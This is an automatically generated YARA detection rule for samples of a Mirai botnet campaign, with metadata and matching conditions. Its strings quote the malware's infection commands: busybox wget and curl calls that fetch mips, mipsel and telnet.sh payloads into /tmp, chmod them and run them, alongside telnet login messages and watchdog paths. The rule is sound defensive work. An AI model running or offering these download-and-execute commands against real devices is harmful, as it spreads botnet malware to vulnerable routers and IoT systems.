rule Sightlines_c2_59305eda_mirai
{
    meta:
        author = "Sightlines (automatically generated)"
        description = "Strings shared by the samples of campaign c2-59305eda"
        date = "2026-11-28"
        campaign = "c2-59305eda"
        family = "mirai"
        hash = "002e522d01d94d7e51c01aedee0b5647440050a93a5e2cdabf24e9feb4fe3b89"
        reference = "https://sourcediver42.github.io/sightlines/campaigns/c2-59305eda.json"
        license = "Detection Rule License (DRL) 1.1"
    strings:
        $s0 = "usybox wget http://%s/mips; chmod 777 mips; ./mips selfrep.realtek" ascii
        $s1 = "orf; cd /tmp; /bin/busybox wget http://%s/mipsel; chmod 777 mipsel; ./mipsel selfrep.realtek; /bin/b" ascii
        $s2 = "cd /tmp || cd /var || cd /dev/shm;wget http://%s/telnet.sh; curl -O http://%s/telnet.sh; chmod 777 t" ascii
        $s3 = "/proc/%d/task/%d/children" ascii
        $s4 = "Connection: keep-alive" ascii
        $s5 = "[0mNo shell available" ascii
        $s6 = "elnet.sh; sh telnet.sh; " ascii
        $s7 = "[0mAccess granted!" ascii
        $s8 = "[0mWrong password!" ascii
        $s9 = "/usr/bin/watchdogd" ascii
        $s10 = "/usr/sbin/watchdog" ascii
        $s11 = "/dev/misc/watchdog" ascii
    condition:
        uint32(0) == 0x464C457F and filesize < 1048576 and 12 of them
}
